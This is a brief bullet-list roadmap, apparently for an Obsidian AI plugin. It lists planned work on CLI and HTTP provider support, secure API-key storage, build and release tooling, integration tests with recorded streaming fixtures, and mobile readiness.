- CLI providers: streaming JSON output modes, read-only permission presets, timeout/kill, Windows `.cmd` support, optional API fallback.
- Secure key storage (Obsidian secret storage / OS keychain when available) and a sync-safe mode that keeps keys out of data.json.
- Build/release: eslint with the Obsidian plugin rules, `typecheck` script, version-bump script covering manifest/package/versions/CHANGELOG, aligned tag style, pinned `obsidian` types, newer esbuild/vitest, removal of the 2.7 MB dead data file.
- Integration tests with recorded SSE fixtures (chunk splits, error events, max_tokens), and chat-lifecycle tests (note switch, edit, reload, sidebar session select, stop/resend).
- Mobile readiness: gate CLI providers behind `Platform.isDesktop` and make the HTTP providers CORS-safe (depends on A8).
